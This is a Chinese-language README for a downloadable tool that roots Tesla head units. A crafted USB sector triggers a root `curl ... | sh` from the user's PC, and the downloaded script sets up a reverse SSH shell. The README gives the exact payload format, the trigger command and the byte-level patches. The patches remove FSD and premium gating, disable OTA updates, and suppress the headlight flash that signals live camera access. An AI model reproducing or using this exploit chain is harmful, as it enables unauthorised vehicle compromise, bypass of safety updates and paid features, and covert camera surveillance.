<div align="center">

# Tesla Root SSH

**特斯拉车机一键 Root + SSH 通道 —— Windows / macOS 双平台**

利用车机 udev 的 `REMOVE_CMD` 触发链：特制 U 盘 → 拔盘触发 → 车机从本机 `HTTP:8000` 下载并执行脚本 → 建立反向 SSH 隧道 → 本机拿到 root shell。

Windows 版（C# / .NET 10 WinForms）与 macOS 版（SwiftUI）功能与中文文案 1:1 对应，**卡密 / 联网激活已完全移除**。

</div>

---

## 目录

- [它做什么](#它做什么)
- [原理](#原理)
- [双平台对照](#双平台对照)
- [仓库结构](#仓库结构)
- [快速开始](#快速开始)
- [五个页面](#五个页面)
- [从源码构建](#从源码构建)
- [发布](#发布)
- [实现细节与已知坑](#实现细节与已知坑)
- [常见问题](#常见问题)
- [免责声明](#免责声明)

---

## 它做什么

车机固件里有一段 udev 规则，会读取 U 盘末尾扇区的内容，把其中的 `E:xxx=yyy` 解析成环境变量，并在拔盘时以 root 执行 `REMOVE_CMD`。本项目就是这条链路的完整实现：

1. 往 U 盘**末尾第 N-2 扇区**写 512 字节（不动其他数据，U 盘里的文件照常保留）
2. U 盘插到车机 USB 口，等 3~5 秒拔出
3. 车机以 root 执行 `curl http://<PC_IP>:8000/fixip.sh | sh`
4. `fixip.sh` 装好一个独立 sshd（:2222）和一个 `revwatch.sh` 守护进程
5. `revwatch.sh` 用 `ssh -R` 把车机 `127.0.0.1:2222` 反向映射到电脑的 `127.0.0.1:2200`
6. 电脑 `ssh -i id_tesla -p 2200 root@127.0.0.1` → 车机 root shell

隧道建立后，图形界面提供**配置开关表**（读车机 `ldvs` 配置、改值、回读校验）、**自定义命令**、**文件管理**（浏览 / 编辑 / 上传 / 下载，保存前自动 `.bak`）、**AI 帮改**（用你自己的 OpenAI 兼容中转，让 AI 从内置候选里挑要改的项）、**车机补丁**（哨兵回放 / 库补丁组 / SR 显示增强）。

---

## 原理

```
        PC (Windows / macOS)                        Tesla 车机 (Linux)
 ─────────────────────────────                 ──────────────────────────────
  agent_server.py   :8000   ────── HTTP ──────▶  curl 拉 fixip.sh / a.sh
                                                 fixip.sh: 装 sshd:2222 + revwatch

  rev_ssh_server.py :2222   ◀── 反向 SSH ──────  revwatch: ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@PC
                                                 (车机用自己的 sshd 监听 2222)

  PC 127.0.0.1:2200 ──隧道──▶ 车机 127.0.0.1:2222  =  root shell
```

- **车机 → PC:2222**：用户固定为 `rev`，用 `id_rev` 私钥认证；服务端只放行转发到 `127.0.0.1/localhost/::1` 的 `{2200, 2201}` 端口
- **PC → `root@127.0.0.1:2200`**：用 `id_tesla` 私钥，得到车机 root shell
- **U 盘载荷格式**：`"Intel Raid ISM Cfg Sig. "` + `\nE:REMOVE_CMD=<命令>\n`，补零到 512 字节；写入 LBA = `总扇区数 - 2`
- **触发命令**：`/bin/sh -c 'for H in <PC_IP>; do curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'`

`/home` 分区重启后保留，所以**落地过一次之后，后续重连不再需要写盘** —— 直接点「只启动 SSH 通道」即可。车机侧的 `revwatch.sh` 从启动（或上次隧道断开）算起 10 分钟内没有建立隧道会自动退出并关闭 sshd，因为两边的地址都可能变化、长期空等没有意义；退出后需要重新插拔 U 盘触发一次 `fixip.sh` 才能再连。车机重启后同理。

---

## 双平台对照

| 方面 | Windows 版 | macOS 版 |
|---|---|---|
| 界面 | C# / .NET 10 WinForms | SwiftUI（单文件 `main.swift`） |
| 后端 | 内嵌 Windows Python 3.13（`scripts/runtime/`）+ asyncssh | 系统 `/usr/bin/python3` + `_vendor/asyncssh` |
| 造盘 | `\\.\PhysicalDriveN` + WMI 枚举 | `/dev/rdiskN` + `diskutil` |
| 提权 | `app.manifest` asInvoker，写盘时提示右键「以管理员身份运行」（UAC） | `sudo` 运行写盘命令 |
| 防火墙 | `netsh advfirewall` | 首次监听系统弹窗「允许来电连接」 |
| 业务脚本 | `agent_server.py` / `rev_ssh_server.py` / `fixip.template.sh` / `a.sh` / 密钥 —— **与原版逐字节一致** | 同上，同一份文件 |
| 卡密验证 | 原版 `trs-activate.pages.dev` + 绑机 —— **已移除** | 同，已移除 |
| 启动页调试 | 环境变量 `TRS_PAGE=1..5` | 环境变量 `ROOTSSH_PAGE=home/config/cmd/files/ai` |
| 崩溃日志 | `%APPDATA%\TeslaRootSSH\crash.log` | `~/Library/Application Support/TeslaRootSSH/` |

`car_config.py` 是唯一有平台差异的业务脚本：Windows 分支把备份写到 `%APPDATA%\TeslaRootSSH\backups` 并强制 stdout 为 UTF-8（见[已知坑](#实现细节与已知坑)）。

---

## 仓库结构

```
tesla-rootssh/
├── win/                      Windows 版（.NET 10 WinForms）
│   ├── *.cs                  界面 + 业务（Page*.cs 对应五个页签）
│   ├── TeslaRootSSH.csproj
│   ├── app.manifest
│   ├── catalog.tsv           车机配置项候选表（320 项）
│   └── scripts/              Python 后端（内嵌 runtime/ 不进仓库）
│       ├── agent_server.py   HTTP :8000
│       ├── rev_ssh_server.py 反向 SSH :2222
│       ├── car_config.py     配置读写 / dump / export
│       ├── fixip.template.sh 车机脚本模板
│       ├── a.sh              车机常驻 agent（可选）
│       └── ssh/              密钥对
├── mac/                      macOS 版（SwiftUI）
│   ├── app/RootSSH/main.swift
│   ├── app/RootSSH/Info.plist
│   ├── build.sh              一键编译 + 打包 + ad-hoc 签名
│   ├── run.sh                启动 / 停止 8000 + 2222
│   ├── make_usb.py           造盘（写盘 / 生成镜像 / 检查 / 恢复）
│   ├── usbdisk.py            纯 Python 造 MBR + FAT32 镜像
│   ├── netinfo.py            探测本机私有 IP / MAC
│   ├── make_fixip.py         用本机 IP 填 fixip.template.sh
│   ├── connect.sh            连车机 root shell
│   └── ssh/
├── docs/
│   └── 安卓移植可行性.md       Android 端移植可行性调研（含 libaums / MINA SSHD 源码核对）
└── assets/
```

---

## 快速开始

### Windows

1. 下载 Release 里的 `TeslaRootSSH-win-x64.zip`，解压到任意目录（**不要只拷 exe，要整个目录**，`scripts/` 必须一起在）
2. 右键 `TeslaRootSSH.exe` →「以管理员身份运行」（写 U 盘需要）
3. ①页选好网卡（显示 PC 的 IP / MAC）→ 选好 U 盘 → 点「一键制作 U 盘并启动 SSH」
4. 把 U 盘插到车机 USB 口，等 3~5 秒拔出
5. 状态栏出现「车机隧道 2200：已连通」后，点「进入 Root SSH」

### macOS

```sh
# 1) 启动服务（会先生成 fixip.sh，再起 8000 / 2222）
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./run.sh

# 2) 制作并写入 U 盘（会清空该盘！先 diskutil list 确认）
#    多网卡时建议用 --ips 只指定「车机同网段的那台 PC 的 IP」
sudo .venv/bin/python make_usb.py --device /dev/rdiskN --yes --ips "192.168.x.y"

# 3) U 盘插车机 USB 口，等 3~5 秒拔出，隧道自动建立

# 4) 连接 root shell
./connect.sh

# 停止
./run.sh stop
```

也可以直接下载 Release 里的 `Tesla-Root-SSH.dmg`，拖进「应用程序」后打开（已 ad-hoc 签名，首次打开需在「系统设置 → 隐私与安全性」点「仍要打开」）。

只生成镜像不写盘，先看效果：

```sh
.venv/bin/python make_usb.py --image tesla_trigger.img --size-mb 64
.venv/bin/python make_usb.py --hex          # 只看 512 字节载荷扇区
```

---

[只读状态监测与代码优化清单](docs/只读状态监测与代码优化.md) 记录了复现数据、状态含义、验收方法和后续建议。

## 五个页面

| 页签 | 作用 |
|---|---|
| **① U 盘 / SSH 通道** | 选网卡（读 IP / MAC）、选 U 盘（显示目标 LBA）、一键制作、只启动 SSH、进入 Root SSH、扇区检查、恢复 U 盘原扇区、实时状态与日志 |
| **② 车机配置开关** | 显示实读数量和快照时间，当前值与默认值分列。缺失时显示“未读取”；勾选改值后写入并**回读校验**，支持「还原初始」「导出 CSV」 |
| **③ 自定义命令** | 单行 Linux 命令通过 SSH 在车机执行，输出/报错实时显示，支持历史（↑↓）、停止、清屏 |
| **④ 文件管理** | `ls -la` 浏览、编辑保存（自动生成 `.bak`）、还原 `.bak`、上传 / 下载（scp 走 :2200） |
| **⑤ AI 帮改** | 填你自己的 OpenAI 兼容中转地址 / Key / 模型；AI **只从内置候选里选**可改项，写入仍走车机 `sdv` 并回读校验 |
| **⑥ 车机补丁** | 都是「改车机自带二进制 / 库 → bind-mount 覆盖 → 重启服务」，不改 `/usr` 原件，车机重启后失效需重跑。**A 哨兵回放**：按**符号名**定位 `QtCarServer` 的 `hasMobileDashcamViewer / mobileDashcamViewerEnabled / hasWebcamFeature`（不再写死偏移）+ `libQtCarGUI` 三处（CN 跳转改 jmp、入口恒 true、`WebcamSwitch::updateSwitch` 去 premium 门控），建远程录像标志文件，并做**实时哨兵**（`hermes-livestream` 去 factory 门控 + `GUI_mobileCameraAccessEnabled=true`）；另有独立按钮**能力全放开**（参考 ZZctines/tesla-infoz-webcam-unlock）：对 `QtCarServer / libQtCarGUI / libQtCarVAPI` 三库按符号名把 10 个 `VehicleUtils` 摄像头能力函数（Capabilities / Feature / MobileDashcam / Summon / Selfie / SentryPreviews / CabinCamera / Photobooth）入口打成 `b001c39090` 恒 true + GUI 的 `WebCamSettings::isAvailable`，另建 `remote_photobooth_enabled`；**不闪灯**（独立按钮）：按符号名定位 `WebcamCommandHandler::headlightTimerTick()`，入口 3 字节换 `31 c0 c3`（`xor eax,eax; ret`，原厂 `41 57 41` 整段替换才栈平衡）—— 这个 tick 在摄像头会话激活期间把 `GUI_headLightFlashRequest` 写成 1，短路后开实时摄像头大灯不再闪；视频 / 音频 / WebRTC 与接近灯、回家照明、远光、转向灯全不动，跟 A 区共用 `/tmp/QtCarServer.patched` 副本，A 区重跑时会自动补回这 3 字节；**B 库补丁组**：`vent`（副驾出风 / 欢迎动画）、`theater`（剧场 / 全挡视频 / 挡内全屏 / Boombox）、`drivemodes`（加速模式 / 牵引力 / TLSSC / 自动换挡 / AP 限速 / USS 十区）、`otahide`（关闭 OTA / 屏蔽更新弹窗）、`summon`（智能召唤 1000m / 配置变化不重启）、`fsd`（FSD 控制权 / 全能力放开 24 处）、`noelon`（17 个服务桩 + odin 远程执行面封堵）；**C SR 显示增强**：`libApVizGodot` 18 处 dd 补丁 + 注入 lane_smooth 代码页 + `ap_visualization.zip` shader / 配色改写；**D EAP 无模块**（sdv 开关法）：`VAPI_autopilot=Enhanced(2)` + 一组 EAP `FEATURE_*` 开关 + 每 5 秒 keepalive + `/home/tesla/fixip.sh` 开机自启，不碰证书 / `.so` / FSD 专属开关；**E 车机重启后一键恢复**：每次启用都记进 `/home/tesla/.trs_state.json`（`/home` 重启保留），重启后照单重放 |

`catalog.tsv` 格式：`键名 \t 类型 \t 模块 \t 中文说明 \t 默认值 \t ...`（320 项，可自行扩充）。

---

## 从源码构建

### Windows

需要 .NET SDK 10（或在 macOS / Linux 上交叉编译需加 `-p:EnableWindowsTargeting=true`）。

```powershell
dotnet publish -c Release -r win-x64 -p:EnableWindowsTargeting=true
# 产物：bin\Release\net10.0-windows\win-x64\publish\
```

`scripts/runtime/`（内嵌 Python 3.13 + asyncssh）不进版本库，需自行准备：把便携版 Python 放进 `scripts/runtime/`，保证 `runtime/python.exe` 存在。没有内嵌 runtime 时会回落到系统 `python`。

⑥ 页 A 区的「定位偏移」用 `qtcarserver.py` 反汇编 `QtCarServer` 重新算补丁偏移，需要 `capstone` + `pyelftools`：

```powershell
scripts\runtime\python.exe -m pip install capstone pyelftools
```

没装也能用——三处偏移会回落到内置表（仅适用固件 `2026.26.200.11`），但换固件后必须装依赖重新定位。

A 区的 GUI 守卫（`libQtCarGUI.so.1.0.0` 的三处）**不写死偏移**：车机上按 ELF 动态符号表（`.dynstr` → `.dynsym` → `st_value` 经 `PT_LOAD` 换算文件偏移）找 `VehicleUtils::hasMobileDashcamViewer` / `mobileDashcamViewerEnabled` / `WebcamSwitch::updateSwitch`，所以换固件也能自己定位；改法同上游 [Tesla-USB-Root](https://github.com/Kaiser-DMr/Tesla-USB-Root) `docs/remote-camera-p12-r211.md` 与 [tesla-cn-live-camera-mod](https://github.com/981773252/tesla-cn-live-camera-mod)：`hasMobileDashcamViewer` 里 `cmp ebp,0x434e` 后面的 `jne 0x27` 改 `eb 0x27`（取消 CN 排除、保留非 CN 分支），`mobileDashcamViewerEnabled` 入口 6 字节改 `b8 01 00 00 00 c3`（恒 true），`WebcamSwitch::updateSwitch` 里 `call …; test al,al; je` 的那条 `je` 抹成 `90 90`（无 premium 时不再禁用实时画面开关）。改完的库与 B 区库补丁组**共用同一份 `/var/car-menu/libGUI.patch` 副本**，偏移/原字节记在同目录 `gui_guard.json`（三处；旧版只记 has/en 两处的记录会只补定位 WebcamSwitch 并升成三处）；两边谁先回滚都会检查对方是否还在用这份副本，只有都不用了才 `umount` + 删副本。

**车机 `/bin/grep` 是 busybox，没有 `-b`。** 所以在车机上定位符号不能 `grep -aboF` 拿字节偏移。`mcu_mod.py` 的 `_sym_stname()` 顺序是：① 只有确认是 GNU grep 才用 `/usr/bin/grep -a -b -o -F`（`--version` 里含 GNU；车机 PATH 里 `/bin/grep` 会先命中 busybox，且 `/bin/grep` 与 `/usr/bin/grep` 是两个不同实体）；② 车机 busybox `strings -t d -n <len>` 在 `.dynstr` 切片里按名字精确匹配；③ 最后兜底 `od -An -v -tx1` 全段 hex + `awk index`。三条都只依赖车机自带命令。

**QtCarServer 的 `hasWebcamFeature` 也按符号动态定位**（`_gui_locate([("webcam", SYM_BIN_WEBCAM)], path=BINPATH)`）：在 QtCarServer 的 `.dynsym` 里找 `_ZN12VehicleUtils16hasWebcamFeatureEv`，入口 6 字节改 `b801000000c3`（上报 `VehicleConfig.webcam_supported` / `VehicleState.webcam_available` = true）。找不到只记一条警告，不挡主流程。

**实时哨兵（Live Camera）**：`mcu_mod.py --live` 做两件事 —— ① `/etc/sv/hermes-livestream/run` 里 `if /usr/bin/is-factory-gated 2>/dev/null; then sv once hermes-livestream; exit 0; fi` 整段 awk 去掉（原件备份 `/tmp/hl_run.orig`，改后 `/tmp/hl_run.patched` 校验无 `is-factory-gated` 且还有 `RunSandbox`），bind-mount 覆盖 run、`sv up hermes-livestream`；② `sdv GUI_mobileCameraAccessEnabled true`（带 10 次重试并用 `lv` 回读确认 `true`）。`--apply` 会顺带做这两步；`--live-revert` 单独还原（`sv down` → 卸挂载 → 删副本 → `sdv … false`）。手机端还要 LSPosed 模块 + `patched.bundle`，并开启哨兵模式（见参考仓库 `phone/LSPosedTeslaBundleHook`）。

**回滚卸载必须「先停服务、再逐层卸、失败 `umount -l` 兜底」。** 原来 `revert()` 只 `umount` 一次且没停服务：qtcar / qtcar-carserver 还映射着被覆盖的库/二进制 → `umount` 报 EBUSY，残层就留在 `/proc/mounts` 里，用户得反复点回滚才能卸掉一层。现在统一走 `_umount_all(target)`：循环最多 8 轮，每轮先数 `/proc/mounts` 里该目标有几层，`umount` 失败就 `umount -l` + `sleep 1` 重试，最后回报 `left=N`；调用方（`revert()` / `revert_gui()` / `revert_live()` / `car_patch.revert_lib()`）都先 `sv stop` 对应服务。`apply` 前也会先卸掉旧层，避免叠第二层。

B 区库补丁组（`car_patch.py` + `tesla_groups.py`）共六组二进制补丁（vent / theater / drivemodes / otahide / summon / fsd），全部改同一份 `/var/car-menu/libGUI.patch` 副本（另改 `libQtCarVAPI.patch`、`libQtCarUtils.patch`），所以做成了**共享副本 + 可组合补丁组**：每组只动自己的字节，回滚一组不会连带回滚其他组；组状态从副本目标字节回读判定（on / off / staged / partial），副本没人用时才卸载并删除。`noelon` 组走纯 shell 分支：把 17 个后台服务的 `run` 用 sleep 桩 bind-mount 覆盖，并把 odin 三个网络脚本改名（sed）。
`fsd` 组移植自上游 [ZZctines/tesla-infoz-fsd-control](https://github.com/ZZctines/tesla-infoz-fsd-control)：`VehicleUtils` / `DasUtils` 共 12 个 FSD 判定恒 true（GUI + VAPI 各 12 处、共 24 处，全部 `b0 01 c3 90 90`），偏移逐条与上游 `patches.txt` 的 od 期望核对一致，与其余五组偏移无冲突。
C 区 SR 显示增强（`sr_enhance.py` + `lane_smooth_data.py`）：**在车机上原地构建**，不搬 155 MB 资源包——只回传 ELF 头 8 KB 算段表布局、zip 中央目录 + 4 个目标条目（shader ~2 KB、三份 `m3_*_colors.tres` 各几百 B），本机改完把字节 `dd` 回车机上的 `/var/car-menu/libApVizGodot.new` / `ap_visualization.new`（28 处库补丁 + 段表/代码页 + zip 条目）。**构建全程 `apviz` 照常跑，只在最后换挂载时停 2 秒**（老版本在开头就 `sv stop apviz` 去 scp 310 MB，macOS OpenSSH 10 的 scp 默认走 SFTP 子系统而车机 sshd 没有 → 挂死在 900 s 超时，且十几分钟里 SR 画面全空、车模消失）。启用前校验副本尺寸（`2,627,856 B`）与 6 处关键字节（与上游 README 一致），失败自动把 `apviz` 拉回。`weights` hook 保留 `498bbf08070000`（reload scene 调用）不 NOP —— 之前把它一起 NOP 掉会让 `start_frame` 崩溃、车模消失。

C 区还有**路口鸟瞰**（上游 `junction_camera.py`）：左右车道数之和 ≥ 门限（`--side` 2 / 3，0 关）且停止线距离 0~25 m 时，自动切 SR 鸟瞰视角（camera pose 0x13），并绕开 3 s 视角锁定。实现是把上游 keystone 汇编的 3 块（0x141b10 的 129 B 决策块 + 0x142992 / 0x14193b 两处跳板）固化成数据写进 `lane_smooth_data.py`（`junc_code` / `junc_writes`），运行时不再需要 keystone；`--side` 只改代码块里那一个立即数字节。启用前先回读原版相机区 0x140540..0x141caf（约 6 KB）比对上游 `CAMERA_HASH`，不符即中止、不动任何字节；关键字节自检 6 → 10 处。

> 两组都**只在固件 `2026.26.200.11` 上验证过**；换固件前先在真机用「读取现状」比对哈希，不要盲点启用。

### macOS

需要 Xcode Command Line Tools（`swiftc` + `xcrun`）。

```sh
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./build.sh          # 编译 SwiftUI → 拷脚本 → 装 _vendor → Info.plist + 图标 → ad-hoc 签名
open app/RootSSH.app
```

`build.sh` 以 macOS 13.0 为部署目标，同时编出 arm64 与 x86_64 合成 universal 二进制；需要调整时改脚本开头的 `DEPLOY`。脚本会用系统 `/usr/bin/python3` 创建 `.venv39` 安装 asyncssh，与应用运行时解释器保持一致。

---

## 发布

推送 `v*` 形式的标签会触发 `.github/workflows/release.yml`：Windows 与 macOS 在 GitHub Actions 上并行构建，各自先跑离线测试，再生成 `TeslaRootSSH-win-x64.zip` 与 `Tesla-Root-SSH.dmg`，连同 `SHA256SUMS.txt` 一起发布为同名 Release。标签名含 `-`（例如 `v1.1.4-rc.1`）时按预发布处理，不接管 Latest。

```sh
git tag v1.1.4 && git push origin v1.1.4
```

Windows 产物不含内嵌 Python 运行时（`scripts/runtime/` 不在版本库中），运行时回落到系统 `python`，需要本机已安装 Python 3 并能在 PATH 中找到。macOS 产物在 CI 上只能做 ad-hoc 签名，首次打开需在「系统设置 → 隐私与安全性」点「仍要打开」；在本地运行 `mac/build.sh` 可获得持久证书签名，TCC 授权跨版本不失效。

---

## 实现细节与已知坑

**U 盘写入位置是 `总扇区数 - 2`，不是最后一个扇区。** Windows 版 `UsbDisk.PayloadOffset()` 按 `(设备长度 / 512 - 2) * 512` 算偏移，再对齐到真实扇区边界；macOS 版 `usbdisk.py` 同理。写错位置车机读不到，且**不会报错**。注意界面显示的 LBA 取自 `IOCTL_DISK_GET_LENGTH_INFO`，不是 WMI 的 `Win32_DiskDrive.Size` —— 后者在虚标容量的 U 盘上会和真实值差出几 MB。

**`catalog.tsv` 必须显式按 UTF-8 读。** Windows 上 Python 子进程 stdout 默认是 ANSI(CP936)，中文会变成 `????`。修法：`car_config.py` 开头 `os.name == "nt"` 时对 `sys.stdout/stderr` 调 `reconfigure(encoding="utf-8")`，`Backend.RunPython` 同时设 `PYTHONUTF8=1` / `PYTHONIOENCODING=utf-8`，读文件用 `Encoding.UTF8`。

**部署必须整体复制目录。** 只拷 `exe + dll` 会因缺 `System.Security.Principal.Windows.dll` 抛 `FileNotFoundException` 后静默退出。用 `xcopy publish C:\TeslaRootSSH\ /E /I /Y /Q`。

**反向 SSH 的端口转发必须显式放行。** asyncssh 的 `SSHServer.server_requested()` 决定是否接受 `ssh -R`；不实现则车机 `ssh -R` 静默失败、`revwatch` 无限重试。本项目的放行条件是 `listen_host ∈ {127.0.0.1, localhost, ::1}` 且 `listen_port ∈ {2200, 2201}`。

**4K 逻辑扇区盘已处理（双平台）。** Windows 版 `UsbDisk.Write()` 先查 `IOCTL_DISK_GET_DRIVE_GEOMETRY_EX` 拿真实逻辑扇区大小；macOS 版 `usbdisk.disk_info()` 从 `diskutil info -plist` 取 `DeviceBlockSize`。两者都「读整块 → 改尾部 512 字节 → 写整块」，4Kn 盘也能写。Windows 写入用 `FILE_FLAG_WRITE_THROUGH`，两平台校验时都**关闭句柄重新打开再读**，绕开写缓存。失败信息带 Win32 错误码的中文说明（写保护 / 4Kn 参数错误 / 设备被占用 / 容量虚标）或首个不一致字节位置，不再统一报成「回读校验失败」。

**macOS 提权写盘走 AppleScript，引号必须用双引号。** `main.swift` 里 `do shell script <script> with administrator privileges` 的脚本串要用 `Backend.osaq()`（AppleScript 双引号字面量，转义 `\` 与 `"`），不能用 `Backend.q()`（shell 单引号）。后者在 AppleScript 里不是字符串定界符，会报 `syntax error: ... 却找到未知的记号 (-2741)`，界面上就显示成「❌ 制作失败」。

**多网卡时建议精确指定 IP。** 自动探测会把 VPN / Parallels / 各类虚拟网卡的私有 IP 都写进触发命令，车机会逐个 `curl`（每个 3 秒超时）。用 `--ips`（mac）或直接在 ①页选网卡（Windows）只写「车机同网段那台 PC 的 IP」，既快又稳。

---

## 常见问题

**Q：状态一直显示「车机隧道 2200：未连接」？**
检查电脑和车机是否在同一可互通的 Wi-Fi；车机侧 `cat /home/tesla/revwatch.log` 看它试了哪些 IP；确认防火墙放行了 8000 / 2222。

**Q：换了 Wi-Fi 之后就不通了？**
需要重新制作 U 盘 —— 触发命令里写死了当时的 PC IP。落地过一次后也可以用「只启动 SSH 通道」+ 车机侧手动 `sh /home/tesla/fixip.sh`（新 IP 会被 `netinfo` 重新填进 `fixip.sh`）。

**Q：U 盘里的文件会不会被清空？**
不会。只写末尾 N-2 那一个 512 字节扇区。「恢复 U 盘原扇区」可以还原（会先备份到 `.bak`）。

**Q：②页的配置读出来是空的？**
隧道未连通时回落到内置 `catalog.tsv`（320 项，只有默认值没有当前值）。连通后走 `car_config.py --dump` 读车机真实值。

**Q：AI 页会不会把我的车机数据传出去？**
不会。API 地址 / Key / 模型只保存在本机，不打包进程序。发给模型的是候选键名与说明，写入始终由本地 `sdv` 执行并回读校验。

---

## 免责声明

本项目仅供**你自己拥有或获授权**车辆的安全研究与自用调试。

- 物理前提：能接触到车机 USB 口
- 适用前提：车机固件支持 udev `REMOVE_CMD` 触发链，且其 `libblkid` 会把 U 盘上的 `E:xxx` 导出成环境变量（不同固件版本需实测）
- 改动车机配置有风险，可能导致功能异常或 OTA 失败。**请先记下原始值，改完确认再离开**；程序在写入前会自动备份
- 研究结束请清理：车机上的 `/home/tesla/fixip.sh`、`revwatch.sh`、`.ssh/sshd_tesla.conf` 及开机自启；电脑上点「停止后台服务」或 `./run.sh stop`

因使用本项目产生的一切后果由使用者自行承担。
